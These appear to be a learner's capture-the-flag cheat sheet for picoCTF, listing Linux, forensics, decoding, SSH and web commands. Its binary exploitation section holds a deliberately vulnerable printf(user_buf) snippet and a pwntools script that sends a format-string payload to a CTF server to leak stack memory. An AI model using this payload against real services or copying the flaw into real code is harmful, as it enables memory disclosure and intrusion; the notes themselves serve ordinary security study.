# Kali Linux | HackforGOV
objdump - similar to gdb breaks down (Ghidra for UI)
gdb
how to use wireshark for CTF

GHIDRA
Windows tab > Define strings

CYBERCHEF
- use BruteForce for possible rotations

Generate specific input
`printf '%.0s1' {1..24}`
`yes 1 | head -n 5` (Generates strings/newline)

Input & save text
`echo "Goodbye, World!" > example.txt`
OR Input THEN save(ctrl+D)
`cat > example.txt`

Decode terminal
`echo -n STRING| base64 -di`

REMEMBER
- strings FILE | grep 'pico' first to find like PCAP
- find other tools online if CONFUSING



### Intro
**Check type of file**
```bash
file filename
```

```bash
# move to root
cd /
# move to home
cd ~
# Linux bash tab auto-complete feature
cd folder[TAB][ANOTHER TAB IF THERE IS OTHER FOLDER]

# make folder
mkdir bin_exploit

# get path
realpath filename
```
**Mark file as executable**
```bash
chmod +x filename.sh
./filename.sh
```
Remove force: `rm -rf file`
Copy file: `cp old_file new_file`
Unzipping: `unzip -P hackforgov forensics4.zip`

**Find in file a string**
```bash
strings tunn3l_v1s10n | grep pico
```

**netcat**
```bash
nc mercury.picoctf.net 59616
```

**psql** - interact with PostreSQL in terminal
```bash
psql -h saturn.picoctf.net -p 56328 -U postgres pico
```

<br>

### Forensics
Basic Metadata viewer: **`$ exiv2`** *e.g. `exiv2 cat.jpg`*
Administrative metadata viewer: **`$ exiftool`** <mark class="hltr-lightgreen">WORKS</mark>
Image viewer with more detail info: **<mark class="hltr-lightgreen">GwenViewer</mark>**

`binwalk` - tool for searching binary images for embedded files and executable code
```bash
binwalk dolls.jpg
binwalk -e dolls.jpg  # extract known files, after verifying it with 'binwalk dolls.jpg'
```

<mark class="hltr-lightgreen">HEX EDITORS</mark>
`xxd` - view image hex
```bash
# xxd - view hex pattern
xxd cat.jpg

# hexedit - edit hex pattern
# Ctrl + X to save
hexedit cat.jpg
```

**wxhexeditor** - Kali Hex Editor program
**hexedit.it** - Online hex editor

**WireShark**
[PicoCTF-2021/Forensics/Wireshark doo dooo do doo.../README.md at master · HHousen/PicoCTF-2021 (github.com)](https://github.com/HHousen/PicoCTF-2021/blob/master/Forensics/Wireshark%20doo%20dooo%20do%20doo.../README.md)

Verify checksum: `sha256sum`

<br>

### Decoder
ASCII converter tool: [ASCII to Text | Convert you ASCII code into Text (duplichecker.com)](https://www.duplichecker.com/ascii-to-text.php)

Encryption tool: [CyberChef (gchq.github.io)](https://gchq.github.io/CyberChef/)
*Found lower right of input*:
- UTF-8
- UTF-16BE
- etc

```python
# Simple use of python encode method
decode = "灩捯䍔䙻ㄶ形楴獟楮獴㌴摟潦弸彥ㄴㅡて㝽"
print(decode.encode('utf-16-be'))
```

```bash
# bash64 command, only works wihtout space
echo zmxhZzzz | base64 --decode && echo
```

<br>

### Binary Exploitation
C code where there is a format string vulnerability
```c
// input: %x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x

char *user_buf = malloc(300 + 1);
printf(user_buf); // printf(FORMAT, ARGUMENT) Will force to print the stack because it can't find the FORMAT
```
```python
# script connects to server and prints the stacks then parses into ASCII

# import pwntools
from pwn import *

# string to write to
s = ""

# open up remote connection
r = remote('mercury.picoctf.net', 53437)

# get to vulnerability
r.recvuntil("View my")
r.send("1\n")
r.recvuntil("What is your API token?\n")

# send string to print stack
r.send("%x" + "-%x"*40 + "\n")

# receive until the line we want
r.recvline()

# read in line
x = r.recvline()

# remove unwanted components
x = x[:-1].decode()

# parse to characters
for i in x.split('-'):
    if len(i) == 8:
        a = bytearray.fromhex(i)

        for b in reversed(a):
            if b > 32 and b < 128:
                s += chr(b)

# print string
print(s)
```

**Check memory address**:
```
gdb BINARY_FILE

info functions
```

<br>

### Web Penetration
**Burp Suite**

**Trying a HEAD request**
```bash
curl -I HEAD -i http://mercury.picoctf.net:53554
```

**<mark class="hltr-lightgreen">Robots.txt</mark>** - a file tells search engine crawlers which URLs the crawler can access on your site.

<br>

### Cryptography
**RSA online tool:** [RSA Cipher Calculator - Online Decoder, Encoder, Translator (dcode.fr)](https://www.dcode.fr/rsa-cipher)

**A1Z26 Cipher**: Number to text (1=A, 2=B)
**Caesar Decoder**: [Caesar Cipher (Shift)](https://www.dcode.fr/caesar-cipher)

### SSH
Secure Shell is used to connect to servers, make changes, perform uploads and exit.
```bash
# format: ssh targetusername@targetwebsite/targetmachine -p portnumber
ssh ctf-player@titan.picoctf.net -p 56087
```

<br>

### Reverse Engineering
G-Code Interpreter: [NC Viewer // GCode Viewer and Machine Simulator](https://ncviewer.com/)

<br>

---
## Python
**String join method**
```py
print("".join([hashlib.sha256(b"MORTON").hexdigest()[x] for x in [4,5,3,6,2,7,1,8]]))
```


<br>

# 
---
- [Basics of BrainFuck](https://gist.github.com/roachhd/dce54bec8ba55fb17d3a)
- [Bash Scripting Tutorial](https://www.freecodecamp.org/news/bash-scripting-tutorial-linux-shell-script-and-command-line-for-beginners/#:~:text=A%20bash%20script%20is%20a,process%20using%20the%20command%20line.)
